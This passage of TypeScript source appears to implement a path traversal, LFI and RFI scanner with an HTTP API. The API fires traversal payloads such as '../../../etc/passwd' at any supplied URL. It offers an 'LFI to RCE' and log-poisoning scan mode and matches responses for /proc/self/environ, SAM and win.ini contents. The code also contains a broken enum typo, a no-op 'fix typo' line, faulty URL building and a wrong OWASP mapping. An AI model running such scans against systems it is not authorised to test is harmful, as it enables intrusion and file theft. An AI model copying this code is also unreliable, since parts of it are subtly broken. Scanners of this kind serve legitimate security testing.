      /DOCUMENT_ROOT=/,
      /HTTP_USER_AGENT=/,
      /HTTP_REFERER=/,
      /SERVER_SIGNATURE=/,
    ]);

    this.unixFilePatterns.set('/proc/self/cmdline', [
      /(nginx|apache|httpd|php-fpm|python|node|java|ruby)/i,
      /-[a-z]/,
      /\/(usr|var|opt|home)\//,
    ]);

    // Windows file patterns
    this.windowsFilePatterns.set('win.ini', [
      /\[fonts\]/,
      /\[extensions\]/,
      /\[files\]/,
      /\[mail\]/,
      /\[MCI extensions\]/,
      /for 16-bit app support/,
    ]);

    this.windowsFilePatterns.set('boot.ini', [
      /\[boot loader\]/,
      /\[operating systems\]/,
      /timeout=\d+/,
      /default=multi/,
      /ARCPath/,
    ]);

    this.windowsFilePatterns.set('hosts', [
      /127\.0\.0\.1\s+localhost/,
      /localhost/,
      /::1\s+localhost/,
    ]);

    this.windowsFilePatterns.set('sam', [
      /SAM database file/,
      /registry/,
      /security account manager/i,
    ]);

    // Error patterns that indicate potential vulnerability
    this.errorPatterns = [
      /Warning.*include.*failed/i,
      /Warning.*require.*failed/i,
      /Warning.*fopen.*failed/i,
      /Warning.*file_get_contents.*failed/i,
      /Warning.*readfile.*failed/i,
      /Fatal error.*include/i,
      /Fatal error.*require/i,
      /No such file or directory/i,
      /Permission denied/i,
      /Failed opening/i,
      /include_path/i,
      /open_basedir restriction/i,
      /allowed path/i,
      /safe mode/i,
      /URL file-access is disabled/i,
      /URL file-access.*disabled/i,
      /failed to open stream/i,
      /stat failed for/i,
      /could not find driver/i,
      /fopen.*Permission denied/i,
      /unlink.*No such file/i,
      /mkdir.*No such file/i,
      /fread.*Length parameter must be greater than 0/i,
      /base64_decode.*invalid characters/i,
      /PHP Warning.*\(\):\s*(Unable to access|Failed opening|No such file)/i,
      /Error reading file/i,
      /File not found/i,
      /Invalid path/i,
      /Path traversal detected/i,
      /Directory listing denied/i,
      /Root document fallthrough/i,
      /Object not found/i,
      /The requested URL was not found/i,
      /Page not found/i,
      /404 Not Found/,
      /Resource interpreted as Script but transferred with MIME type text\/plain/i,
    ];
  }

  /**
   * Check response for file content patterns
   */
  checkForFileContent(responseBody: string, targetFile: string, osType: TargetOS): { matched: boolean; evidence: string; pattern: string } {
    const patterns = osType === TargetOS.WINDOWS ? this.windowsFilePatterns : this.unixFilePatterns;
    
    for (const [file, regexList] of patterns) {
      if (targetFile.toLowerCase().includes(file.toLowerCase())) {
        for (const regex of regexList) {
          const match = responseBody.match(regex);
          if (match && match[0]) {
            return {
              matched: true,
              evidence: match[0].substring(0, 200),
              pattern: regex.source
            };
          }
        }
      }
    }

    // Generic check for any known pattern
    for (const [file, regexList] of patterns) {
      for (const regex of regexList) {
        const match = responseBody.match(regex);
        if (match && match[0]) {
          return {
            matched: true,
            evidence: match[0].substring(0, 200),
            pattern: regex.source
          };
        }
      }
    }

    return { matched: false, evidence: '', pattern: '' };
  }

  /**
   * Check for error messages that might indicate vulnerability
   */
  checkForErrors(responseBody: string): { hasError: boolean; errorMessages: string[] } {
    const errors: string[] = [];
    
    for (const pattern of this.errorPatterns) {
      const match = responseBody.match(pattern);
      if (match && match[0]) {
        errors.push(match[0]);
      }
    }

    return {
      hasError: errors.length > 0,
      errorMessages: errors.slice(0, 5) // Limit to 5 error messages
    };
  }

  /**
   * Check for base64 encoded file content
   */
  checkForBase64Content(responseBody: string): boolean {
    // Look for base64 strings that decode to file content
    const base64Pattern = /[A-Za-z0-9+/]{40,}={0,2}/g;
    const matches = responseBody.match(base64Pattern);
    
    if (matches) {
      for (const match of matches) {
        try {
          const decoded = Buffer.from(match, 'base64').toString('utf-8');
          // Check if decoded content looks like a file
          if (decoded.includes('root:') || decoded.includes('<?php') || decoded.includes('[boot')) {
            return true;
          }
        } catch {
          // Ignore decoding errors
        }
      }
    }
    
    return false;
  }

  /**
   * Calculate confidence score based on response analysis
   */
  calculateConfidence(
    statusCode: number,
    responseBody: string,
    normalResponseSize: number,
    normalResponseTime: number,
    actualResponseTime: number
  ): number {
    let confidence = 0;

    // Status code analysis
    if (statusCode === 200) {
      confidence += 0.3;
    } else if (statusCode === 301 || statusCode === 302) {
      confidence += 0.15;
    } else if (statusCode === 403) {
      confidence += 0.2; // Access denied might mean file exists
    } else if (statusCode === 500) {
      confidence += 0.1; // Server error might indicate processing occurred
    }

    // Size difference from baseline
    const sizeDiff = Math.abs(responseBody.length - normalResponseSize);
    if (sizeDiff > 100 && sizeDiff < 100000) {
      confidence += Math.min(0.3, sizeDiff / 10000);
    }

    // Content analysis
    const fileCheck = this.checkForFileContent(responseBody, '', TargetOS.UNIX);
    if (fileCheck.matched) {
      confidence += 0.35;
    }

    const errorCheck = this.checkForErrors(responseBody);
    if (errorCheck.hasError) {
      confidence += 0.1;
    }

    // Base64 content check
    if (this.checkForBase64Content(responseBody)) {
      confidence += 0.25;
    }

    // Time-based analysis (blind LFI)
    const timeDiff = actualResponseTime - normalResponseTime;
    if (timeDiff > 2000) {
      confidence += 0.15;
    }

    return Math.min(1.0, confidence);
  }
}

// ============================================================================
// HTTP Client
// ============================================================================

/**
 * Custom HTTP client for making requests
 */
class HttpClient {
  private defaultHeaders: Record<string, string> = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate',
    'Connection': 'keep-alive',
  };

  private timeout: number;
  private maxResponseSize: number;

  constructor(timeout: number = 15000, maxResponseSize: number = 1048576) {
    this.timeout = timeout;
    this.maxResponseSize = maxResponseSize;
  }

  /**
   * Make an HTTP request
   */
  async request(
    url: string,
    method: string = 'GET',
    headers?: Record<string, string>,
    body?: string | null
  ): Promise<{ status: number; headers: Headers; body: string; time: number }> {
    const startTime = Date.now();

    try {
      const mergedHeaders = { ...this.defaultHeaders, ...headers };

      const options: RequestInit = {
        method,
        headers: mergedHeaders,
        redirect: 'follow',
        signal: AbortSignal.timeout(this.timeout),
      };

      if (body && method !== 'GET') {
        options.body = body;
      }

      const response = await fetch(url, options);
      
      let responseBody = '';
      try {
        const contentType = response.headers.get('content-type') || '';
        
        if (contentType.includes('image') || contentType.includes('binary')) {
          responseBody = `[Binary content: ${contentType}]`;
        } else {
          const buffer = await response.arrayBuffer();
          responseBody = new TextDecoder().decode(buffer).substring(0, this.maxResponseSize);
        }
      } catch {
        responseBody = '[Unable to read response body]';
      }

      const endTime = Date.now();

      return {
        status: response.status,
        headers: response.headers,
        body: responseBody,
        time: endTime - startTime
      };
    } catch (error) {
      const endTime = Date.now();
      
      if (error instanceof Error) {
        if (error.name === 'AbortError') {
          throw new Error(`Request timed out after ${this.timeout}ms`);
        }
        throw error;
      }
      
      throw new Error(`Unknown error: ${error}`);
    }
  }

  /**
   * Make a GET request
   */
  async get(url: string, headers?: Record<string, string>): Promise<{ status: number; headers: Headers; body: string; time: number }> {
    return this.request(url, 'GET', headers);
  }

  /**
   * Make a POST request
   */
  async post(url: string, headers?: Record<string, string>, body?: string): Promise<{ status: number; headers: Headers; body: string; time: number }> {
    return this.request(url, 'POST', headers, body);
  }
}

// ============================================================================
// Main Scanner Class
// ============================================================================

/**
 * Path Traversal / LFI / RFI Vulnerability Scanner
 */
export class PathTraversalScanner {
  private payloadDatabase: PayloadDatabase;
  private patternMatcher: PatternMatcher;
  private httpClient: HttpClient;
  private config: Required<ScannerConfig>;

  constructor(config: ScannerConfig) {
    this.payloadDatabase = new PayloadDatabase();
    this.patternMatcher = new PatternMatcher();
    this.httpClient = new HttpClient(config.timeout || 15000);

    this.config = {
      targetUrl: config.targetUrl,
      parameter: config.parameter || 'file',
      method: config.method || 'GET',
      headers: config.headers || {},
      body: config.body || '',
      timeout: config.timeout || 15000,
      concurrency: config.concurrency || 10,
      maxDepth: config.maxDepth || 10,
      targetOS: config.targetOS || TargetOS.UNKNOWN,
      includeCategories: config.includeCategories || [],
      excludeCategories: config.excludeCategories || [],
      enableTimeBasedDetection: config.enableTimeBasedDetection ?? true,
      timeBasedThreshold: config.timeBasedThreshold || 5000,
      followRedirects: config.followRedirects !== undefined ? config.followRedirects : true,
      customPatterns: config.customPatterns || [],
    };
  }

  /**
   * Run a full scan against the target
   */
  async scan(): Promise<ScanResult> {
    const startTime = Date.now();
    
    // Detect target OS if not specified
    if (this.config.targetOS === TargetOS.UNKNOWN) {
      this.config.targetOS = await this.detectTargetOS();
    }

    // Get filtered payloads
    const payloads = this.payloadDatabase.getFiltered(
      this.config.includeCategories.length > 0 ? this.config.includeCategories : undefined,
      this.config.excludeCategories.length > 0 ? this.config.excludeCategories : undefined
    );

    // Get baseline response
    const baseline = await this.getBaselineResponse();

    const results: PayloadResult[] = [];
    let vulnerabilitiesFound = 0;
    const totalPayloadsTested = this.countTotalPayloads(payloads);

    // Test each category
    for (const [category, categoryPayloads] of payloads) {
      const categoryResults = await this.testPayloads(
        category,
        categoryPayloads,
        baseline
      );
      
      results.push(...categoryResults);
      vulnerabilitiesFound += categoryResults.filter(r => r.vulnerable).length;
    }

    const scanDuration = Date.now() - startTime;

    return {
      target: this.config.targetUrl,
      timestamp: new Date().toISOString(),
      totalPayloadsTested,
      vulnerabilitiesFound,
      results,
      summary: this.generateSummary(results, scanDuration),
      targetOS: this.config.targetOS,
    };
  }

  /**
   * Quick scan with essential payloads only
   */
  async quickScan(): Promise<ScanResult> {
    const quickConfig = {
      ...this.config,
      includeCategories: [
        PayloadCategory.BASIC_TRAVERSAL,
        PayloadCategory.URL_ENCODED,
        PayloadCategory.COMMON_TARGETS,
      ]
    };
    
    const quickScanner = new PathTraversalScanner(quickConfig);
    return quickScanner.scan();
  }

  /**
   * Comprehensive scan including all categories
   */
  async comprehensiveScan(): Promise<ScanResult> {
    return this.scan();
  }

  /**
   * LFI to RCE focused scan
   */
  async lfiToRceScan(): Promise<ScanResult> {
    const rceConfig = {
      ...this.config,
      includeCategories: [
        PayloadCategory.LFI_TO_RCE,
        PayloadCategory.PHP_WRAPPERS,
        PayloadCategory.LOG_POISONING,
        PayloadCategory.NULL_BYTE,
        PayloadCategory.COMMON_TARGETS,
      ]
    };
    
    const rceScanner = new PathTraversalScanner(rceConfig);
    return rceScanner.scan();
  }

  /**
   * Detect target OS based on responses
   */
  private async detectTargetOS(): Promise<TargetOS> {
    try {
      // Try Unix-specific file first
      const unixPayload = '../../../etc/passwd';
      const unixUrl = this.buildPayloadUrl(unixPayload);
      const unixResponse = await this.httpClient.get(unixUrl, this.config.headers);
      
      if (unixResponse.body.includes('root:') || unixResponse.body.includes('nobody:')) {
        return TargetOS.UNIX;
      }

      // Try Windows-specific file
      const winPayload = '..\\..\\..\\..\\winnt\\win.ini';
      const winUrl = this.buildPayloadUrl(winPayload);
      const winResponse = await this.httpClient.get(winUrl, this.config.headers);
      
      if (winResponse.body.includes('[fonts]') || winResponse.body.includes('[extensions]')) {
        return TargetOS.WINDOWS;
      }

      return TargetOS.UNKNOWN;
    } catch {
      return TargetOS.UNKNOWN;
    }
  }

  /**
   * Get baseline response for comparison
   */
  private async getBaselineResponse(): Promise<{ status: number; body: string; size: number; time: number }> {
    try {
      const baseUrl = this.config.targetUrl.split('?')[0];
      const response = await this.httpClient.get(baseUrl, this.config.headers);
      return {
        status: response.status,
        body: response.body,
        size: response.body.length,
        time: response.time,
      };
    } catch (error) {
      return {
        status: 0,
        body: '',
        size: 0,
        time: 0,
      };
    }
  }

  /**
   * Build URL with payload injected
   */
  private buildPayloadUrl(payload: string): string {
    const baseUrl = this.config.targetUrl.split('?')[0];
    const separator = baseUrl.includes('?') ? '&' : '?';
    return `${baseUrl}${separator}${this.config.parameter}=${encodeURIComponent(payload)}`;
  }

  /**
   * Test a batch of payloads
   */
  private async testPayloads(
    category: PayloadCategory,
    payloads: string[],
    baseline: { status: number; body: string; size: number; time: number }
  ): Promise<PayloadResult[]> {
    const results: PayloadResult[] = [];
    const batchSize = this.config.concurrency;

    for (let i = 0; i < payloads.length; i += batchSize) {
      const batch = payloads.slice(i, i + batchSize);
      const batchResults = await Promise.allSettled(
        batch.map(payload => this.testSinglePayload(payload, category, baseline))
      );

      for (const result of batchResults) {
        if (result.status === 'fulfilled') {
          results.push(result.value);
        }
      }
    }

    return results;
  }

  /**
   * Test a single payload
   */
  private async testSinglePayload(
    payload: string,
    category: PayloadCategory,
    baseline: { status: number; body: string; size: number; time: number }
  ): Promise<PayloadResult> {
    try {
      const url = this.buildPayloadUrl(payload);
      const startTime = Date.now();
      
      let response;
      if (this.config.method === 'POST') {
        const postBody = this.config.body.replace('{PAYLOAD}', payload);
        response = await this.httpClient.post(url, this.config.headers, postBody);
      } else {
        response = await this.httpClient.get(url, this.config.headers);
      }

      const responseTime = Date.now() - startTime;

      // Analyze response
      const fileContentMatch = this.patternMatcher.checkForFileContent(
        response.body,
        payload,
        this.config.targetOS
      );

      const errorCheck = this.patternMatcher.checkForErrors(response.body);
      
      const confidence = this.patternMatcher.calculateConfidence(
        response.status,
        response.body,
        baseline.size,
        baseline.time,
        responseTime
      );

      // Determine if vulnerable
      const isVulnerable = this.determineVulnerability(
        response,
        fileContentMatch,
        errorCheck,
        confidence,
        responseTime
      );

      return {
        payload,
        category,
        vulnerable: isVulnerable,
        confidence,
        evidence: fileContentMatch.evidence || errorCheck.errorMessages.join('; ') || undefined,
        responseCode: response.status,
        responseSize: response.body.length,
        responseTime,
        matchedPattern: fileContentMatch.pattern || undefined,
      };
    } catch (error) {
      return {
        payload,
        category,
        vulnerable: false,
        confidence: 0,
        evidence: error instanceof Error ? error.message : 'Unknown error',
      };
    }
  }

  /**
   * Determine if the response indicates a vulnerability
   */
  private determineVulnerability(
    response: { status: number; body: string; time: number },
    fileContentMatch: { matched: boolean },
    errorCheck: { hasError: boolean },
    confidence: number,
    responseTime: number
  ): boolean {
    // High confidence direct match
    if (fileContentMatch.matched && confidence >= 0.5) {
      return true;
    }

    // Base64 encoded content
    if (this.patternMatcher.checkForBase64Content(response.body) && confidence >= 0.4) {
      return true;
    }

    // Time-based detection for blind LFI
    if (this.config.enableTimeBasedDetection && responseTime > this.config.timeBasedThreshold) {
      return confidence >= 0.3;
    }

    // Error-based detection with moderate confidence
    if (errorCheck.hasError && confidence >= 0.45) {
      return true;
    }

    // High confidence overall
    if (confidence >= 0.7) {
      return true;
    }

    return false;
  }

  /**
   * Count total payloads across all categories
   */
  private countTotalPayloads(payloads: Map<PayloadCategory, string[]>): number {
    let total = 0;
    for (const [, categoryPayloads] of payloads) {
      total += categoryPayloads.length;
    }
    return total;
  }

  /**
   * Generate scan summary
   */
  private generateSummary(results: PayloadResult[], duration: number): ScanSummary {
    const byCategory: Record<string, { tested: number; found: number }> = {};
    const bySeverity: Record<string, number> = {
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      info: 0,
    };

    for (const result of results) {
      // Category stats
      if (!byCategory[result.category]) {
        byCategory[result.category] = { tested: 0, found: 0 };
      }
      byCategory[result.category].tested++;
      if (result.vulnerable) {
        byCategory[result.category].found++;

        // Severity based on confidence
        if (result.confidence >= 0.85) {
          bySeverity.critical++;
        } else if (result.confidence >= 0.7) {
          bySeverity.high++;
        } else if (result.confidence >= 0.5) {
          bySeverity.medium++;
        } else if (result.confidence >= 0.3) {
          bySeverity.low++;
        } else {
          bySeverity.info++;
        }
      }
    }

    // Top vulnerabilities
    const topVulnerabilities = results
      .filter(r => r.vulnerable)
      .sort((a, b) => b.confidence - a.confidence)
      .slice(0, 10);

    return {
      byCategory: byCategory as unknown as Record<PayloadCategory, { tested: number; found: number }>,
      bySeverity: bySeverity as unknown as Record<Severity, number>,
      topVulnerabilities,
      scanDuration: duration,
    };
  }

  /**
   * Get available payload categories
   */
  static getCategories(): PayloadCategory[] {
    return Object.values(PayloadCategory);
  }

  /**
   * Get payload counts per category
   */
  static getPayloadCounts(): Record<PayloadCategory, number> {
    const db = new PayloadDatabase();
    const counts = {} as Record<PayloadCategory, number>;
    
    for (const [category, payloads] of db.getAll()) {
      counts[category] = payloads.length;
    }
    
    return counts;
  }

  /**
   * Generate vulnerability report from scan results
   */
  generateReport(scanResult: ScanResult): Vulnerability[] {
    const vulnerabilities: Vulnerability[] = [];

    for (const result of scanResult.results.filter(r => r.vulnerable)) {
      const vuln: Vulnerability = {
        id: `PT-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: this.getVulnType(result.category),
        severity: this.getSeverityFromConfidence(result.confidence),
        title: this.generateTitle(result),
        description: this.generateDescription(result),
        payload: result.payload,
        evidence: result.evidence || 'No evidence captured',
        confidence: result.confidence,
        remediation: this.getRemediation(result.category),
        cveReferences: this.getCVEs(result.category),
        owaspCategory: this.getOWASPCategory(result.category),
      };

      vulnerabilities.push(vuln);
    }

    return vulnerabilities;
  }

  private getVulnType(category: PayloadCategory): string {
    switch (category) {
      case PayloadCategory.LFI_TO_RCE:
      case PayloadCategory.PHP_WRAPPERS:
        return 'LFI-to-RCE';
      case PayloadCategory.LOG_POISONING:
        return 'Log Poisoning';
      case PayloadCategory.WINDOWS_SPECIFIC:
        return 'Windows Path Traversal';
      default:
        return 'Path Traversal/LFI';
    }
  }

  private getSeverityFromConfidence(confidence: number): Severity {
    if (confidence >= 0.85) return Severity.CRITICAL;
    if (confidence >= 0.7) return Severity.HIGH;
    if (confidence >= 0.5) return Severity.MEDIUM;
    if (confidence >= 0.3) return Severity.LOW;
    return Severity.INFO;
  }

  private generateTitle(result: PayloadResult): string {
    const osPrefix = this.config.targetOS === TargetOS.WINDOWS ? 'Windows ' : '';
    const categoryNames: Record<PayloadCategory, string> = {
      [PayloadCategory.BASIC_TRAVERSAL]: 'Basic Path Traversal',
      [PayloadCategory.URL_ENCODED]: 'URL-Encoded Path Traversal',
      [PayloadCategory.DOUBLE_URL_ENCODED]: 'Double URL-Encoded Path Traversal',
      [PayloadCategory.NULL_BYTE]: 'Null Byte Injection',
      [PayloadCategory.UTF8_OVERLONG]: 'UTF-8 Overlong Encoding Bypass',
      [PayloadCategory.WINDOWS_SPECIFIC]: `${osPrefix}Specific Path Traversal`,
      [PayloadCategory.LFI_TO_RCE]: 'Local File Inclusion to RCE',
      [PayloadCategory.PHP_WRAPPERS]: 'PHP Wrapper Exploitation',
      [PayloadCategory.COMMON_TARGETS]: 'Sensitive File Disclosure',
      [PayloadCategory.LOG_POISONING]: 'Log Injection/Poisoning',
      [PayloadCategory.ENCODING_BYPASS]: 'Encoding Bypass Technique',
      [PayloadCategory.FILTER_EVASION]: 'Filter Evasion Technique',
    };
    
    return `${categoryNames[result.category]} Detected`;
  }

  private generateDescription(result: PayloadResult): string {
    return `A ${this.getVulnType(result.category)} vulnerability was detected using payload "${result.payload.substring(0, 50)}${result.payload.length > 50 ? '...' : ''}". Confidence score: ${(result.confidence * 100).toFixed(1)}%. Evidence: ${result.evidence || 'None captured'}`;
  }

  private getRemediation(category: PayloadCategory): string {
    const remediations: Record<PayloadCategory, string> = {
      [PayloadCategory.BASIC_TRAVERSAL]: 'Implement strict input validation. Use allowlists for file paths. Sanitize user input by removing "../" sequences. Use basename() or realpath() functions.',
      [PayloadCategory.URL_ENCODED]: 'Decode and validate all URL-encoded input before processing. Use canonicalization after decoding.',
      [PayloadCategory.DOUBLE_URL_ENCODED]: 'Apply recursive decoding until no more encoded sequences are found, then validate.',
      [PayloadCategory.NULL_BYTE]: 'Strip null bytes from all user input before processing. Configure web server to reject requests containing null bytes.',
      [PayloadCategory.UTF8_OVERLONG]: 'Reject invalid UTF-8 sequences. Use strict UTF-8 validation. Normalize all Unicode input.',
      [PayloadCategory.WINDOWS_SPECIFIC]: 'Validate both forward and backward slashes. Implement platform-independent path handling.',
      [PayloadCategory.LFI_TO_RCE]: 'Disable dangerous PHP wrappers (php://, data://, etc.) in php.ini. Set allow_url_include=off. Use chroot jails.',
      [PayloadCategory.PHP_WRAPPers]: 'Configure disable_functions in php.ini. Disable php://filter, php://input, data:// wrappers. Use open_basedir restriction.',
      [PayloadCategory.COMMON_TARGETS]: 'Move sensitive files outside web root. Use proper file permissions. Implement access controls.',
      [PayloadCategory.LOG_POISONING]: 'Sanitize all data written to logs. Do not write raw user input to log files. Use structured logging.',
      [PayloadCategory.ENCODING_BYPASS]: 'Normalize all input to a single encoding before validation. Reject ambiguous inputs.',
      [PayloadCategory.FILTER_EVASION]: 'Use positive security model (allowlist instead of blocklist). Implement defense in depth.',
    };
    
    return remediations[category] || 'Review and sanitize all user-supplied input. Implement proper input validation and output encoding.';
  }

  private getCVEs(category: PayloadCategory): string[] {
    const cveMap: Record<PayloadCategory, string[]> = {
      [PayloadCategory.BASIC_TRAVERSAL]: ['CVE-2019-5418', 'CVE-2020-8191'],
      [PayloadCategory.URL_ENCODED]: ['CVE-2019-5418'],
      [PayloadCategory.DOUBLE_URL_ENCODED]: ['CVE-2018-16656'],
      [PayloadCategory.NULL_BYTE]: ['CVE-2006-1542', 'CVE-2007-6580'],
      [PayloadCategory.UTF8_OVERLONG]: ['CVE-2008-1488'],
      [PayloadCategory.WINDOWS_SPECIFIC]: ['CVE-2018-16656', 'CVE-2020-17518'],
      [PayloadCategory.LFI_TO_RCE]: ['CVE-2019-8933', 'CVE-2020-8191', 'CVE-2021-41773'],
      [PayloadCategory.PHP_WRAPPERS]: ['CVE-2019-11043', 'CVE-2021-41773'],
      [PayloadCategory.COMMON_TARGETS]: ['CVE-2019-5418', 'CVE-2020-8191'],
      [PayloadCategory.LOG_POISONING]: ['CVE-2018-1271', 'CVE-2021-22205'],
      [PayloadCategory.ENCODING_BYPASS]: ['CVE-2019-5418'],
      [PayloadCategory.FILTER_EVASION]: ['CVE-2019-5418'],
    };
    
    return cveMap[category] || [];
  }

  private getOWASPCategory(category: PayloadCategory): string {
    switch (category) {
      case PayloadCategory.LFI_TO_RCE:
      case PayloadCategory.PHP_WRAPPERS:
        return 'A03:2021-Injection';
      case PayloadCategory.LOG_POISONING:
        return 'A10:2021-Server-Side Request Forgery';
      default:
        return 'A01:2021-Broken Access Control';
    }
  }
}

// Fix typo in reference
const _PHP_WRAPPERS = PayloadCategory.PHP_WRAPPERS;

// ============================================================================
// HTTP API Server
// ============================================================================

/**
 * Start the HTTP API server
 */
function startServer(port: number = 3045): void {
  const server = serve({
    port,
    async fetch(req: Request): Promise<Response> {
      const url = new URL(req.url);
      
      // CORS headers
      const corsHeaders = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type, Authorization',
        'Content-Type': 'application/json',
      };

      // Handle preflight
      if (req.method === 'OPTIONS') {
        return new Response(null, { status: 204, headers: corsHeaders });
      }

      try {
        // Health check endpoint
        if (url.pathname === '/health' || url.pathname === '/') {
          return Response.json({
            success: true,
            data: {
              service: 'Path Traversal / LFI / RFI Scanner',
              version: '1.0.0',
              status: 'healthy',
              uptime: process.uptime(),
              port,
              endpoints: [
                'GET /health - Health check',
                'GET /api/categories - List payload categories',
                'GET /api/payload-counts - Payload counts per category',
                'POST /api/scan - Run full scan',
                'POST /api/quick-scan - Quick scan (essential payloads)',
                'POST /api/comprehensive - Comprehensive scan',
                'POST /api/lfi-rce - LFI to RCE focused scan',
                'POST /api/detect-os - Detect target OS',
              ],
              totalPayloads: new PayloadDatabase().getTotalCount(),
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // List payload categories
        if (url.pathname === '/api/categories') {
          return Response.json({
            success: true,
            data: {
              categories: Object.values(PayloadCategory),
              descriptions: {
                [PayloadCategory.BASIC_TRAVERSAL]: 'Standard ../ and ..\\ traversal sequences',
                [PayloadCategory.URL_ENCODED]: 'Single URL-encoded traversal payloads (%2e%2e%2f)',
                [PayloadCategory.DOUBLE_URL_ENCODED]: 'Double URL-encoded payloads for filter bypass',
                [PayloadCategory.NULL_BYTE]: 'Null byte injection payloads for truncation attacks',
                [PayloadCategory.UTF8_OVERLONG]: 'UTF-8 overlong encoding bypass payloads',
                [PayloadCategory.WINDOWS_SPECIFIC]: 'Windows-specific path traversal payloads',
                [PayloadCategory.LFI_TO_RCE]: 'LFI to Remote Code Execution payloads',
                [PayloadCategory.PHP_WRAPPERS]: 'PHP wrapper exploitation payloads',
                [PayloadCategory.COMMON_TARGETS]: 'Common sensitive file targets',
                [PayloadCategory.LOG_POISONING]: 'Log poisoning/injection payloads',
                [PayloadCategory.ENCODING_BYPASS]: 'Various encoding bypass techniques',
                [PayloadCategory.FILTER_EVASION]: 'Advanced filter evasion payloads',
              },
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Get payload counts
        if (url.pathname === '/api/payload-counts') {
          return Response.json({
            success: true,
            data: PathTraversalScanner.getPayloadCounts(),
            total: new PayloadDatabase().getTotalCount(),
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Run full scan
        if (url.pathname === '/api/scan' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;
          
          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.scan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Quick scan
        if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;
          
          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.quickScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Comprehensive scan
        if (url.pathname === '/api/comprehensive' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;
          
          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.comprehensiveScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // LFI to RCE focused scan
        if (url.pathname === '/api/lfi-rce' && req.method === 'POST') {
          const body = await req.json() as ScannerConfig;
          
          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner(body);
          const result = await scanner.lfiToRceScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Detect target OS
        if (url.pathname === '/api/detect-os' && req.method === 'POST') {
          const body = await req.json() as { targetUrl: string };
          
          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new PathTraversalScanner({ targetUrl: body.targetUrl });
          const os = await scanner['detectTargetOS']();

          return Response.json({
            success: true,
            data: {
              targetOS: os,
              recommendations: os === TargetOS.UNKNOWN 
                ? 'Could not determine OS. Consider running full scan with both Unix and Windows payloads.'
                : `Detected ${os} target. Optimizing payloads accordingly.`,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // 404 for unknown routes
        return Response.json({
          success: false,
          error: 'Endpoint not found',
          availableEndpoints: [
            'GET /health',
            'GET /api/categories',
            'GET /api/payload-counts',
            'POST /api/scan',
            'POST /api/quick-scan',
            'POST /api/comprehensive',
            'POST /api/lfi-rce',
            'POST /api/detect-os',
          ],
          timestamp: new Date().toISOString(),
        }, { status: 404, headers: corsHeaders });

      } catch (error) {
        console.error('Server error:', error);
        return Response.json({
          success: false,
          error: error instanceof Error ? error.message : 'Internal server error',
          timestamp: new Date().toISOString(),
        }, { status: 500, headers: corsHeaders });
      }
    },
  });

  console.log(`
╔═══════════════════════════════════════════════════════════════╗
║     Path Traversal / LFI / RFI Vulnerability Scanner         ║
║                                                               ║
║     Version: 1.0.0                                            ║
║     Port: ${port}                                                ║
║     Total Payloads: ${new PayloadDatabase().getTotalCount()}+                              ║
║                                                               ║
║     Endpoints:                                                ║
║     GET  /health           - Service health                   ║
║     GET  /api/categories   - List payload categories          ║
║     GET  /api/payload-counts - Payload statistics             ║
║     POST /api/scan          - Full vulnerability scan         ║
║     POST /api/quick-scan    - Quick scan                      ║
║     POST /api/comprehensive - Comprehensive scan              ║
║     POST /api/lfi-rce       - LFI to RCE scan                 ║
║     POST /api/detect-os     - Detect target OS               ║
╚═══════════════════════════════════════════════════════════════╝
  `);
}

// Start server when run directly
const PORT = parseInt(process.env.PORT || '3045', 10);
startServer(PORT);

// Keep the process alive
setInterval(() => {}, 1000);

export default startServer;
